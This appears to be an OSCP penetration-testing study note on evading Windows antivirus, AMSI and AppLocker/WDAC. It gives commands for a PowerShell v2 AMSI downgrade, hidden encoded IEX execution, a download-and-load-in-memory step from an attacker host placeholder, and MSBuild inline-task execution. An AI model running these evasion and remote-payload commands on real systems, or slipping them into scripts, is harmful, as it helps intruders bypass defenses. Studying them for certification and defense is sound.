---
title: AV/EDR and application-control bypass
description: Get payloads to run past AMSI, AppLocker/WDAC, and AV — AMSI downgrade,
  signed-LOLBIN execution (MSBuild), and PowerShell encoding/reflection.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - av-evasion
  - applocker
---

# AV/EDR and application-control bypass

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]]

Scope evasion to the one or two products the target actually runs — recon the AV/EDR first, then test payloads against a copy in your own lab, never public scanners (VirusTotal shares samples with vendors).

## AMSI downgrade

AMSI (script-content scanning) arrived in PowerShell v3. If v2 is still installed, it runs without AMSI:

```powershell
powershell.exe -Version 2 -nop -w hidden -c "<command>"     # run under PS v2, which predates AMSI
```

Defeating AMSI only stops script-content scanning — the AV/EDR engine still has to be evaded separately.

## PowerShell execution and encoding

```powershell
powershell.exe -nop -ep bypass -w hidden -file .\script.ps1          # bypass execution policy (not a security boundary)
$b=[Text.Encoding]::Unicode.GetBytes('IEX(...)'); powershell -nop -w hidden -e ([Convert]::ToBase64String($b))   # base64 (UTF-16LE) command
```

In-memory .NET load avoids dropping an exe to disk:

```powershell
$bytes=(Invoke-WebRequest "http://<LHOST>/tool.exe" -UseBasicParsing).Content   # fetch assembly bytes
[System.Reflection.Assembly]::Load($bytes)                                       # load and run in memory
```

## MSBuild inline tasks (application-control bypass)

`MSBuild.exe` ships with .NET and is Microsoft-signed, so AppLocker/WDAC usually allow it. It compiles and runs arbitrary C# from an inline task in a `.csproj`/`.xml` — no separate compiler or binary:

```cmd
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe project.xml    # compile + run the inline task's C# at build time
```

## Why signed LOLBINs slip through

Application control (AppLocker, WDAC, Carbon Black) decides by **path, hash, or signer**. A signed LOLBIN like MSBuild, `InstallUtil`, or `regsvr32`, or relocating/altering a blocked file, can satisfy a signer/path allow rule. Browse [lolbas-project](https://lolbas-project.github.io/) for a technique that matches the host's policy, and prefer living-off-the-land over dropping flagged binaries.
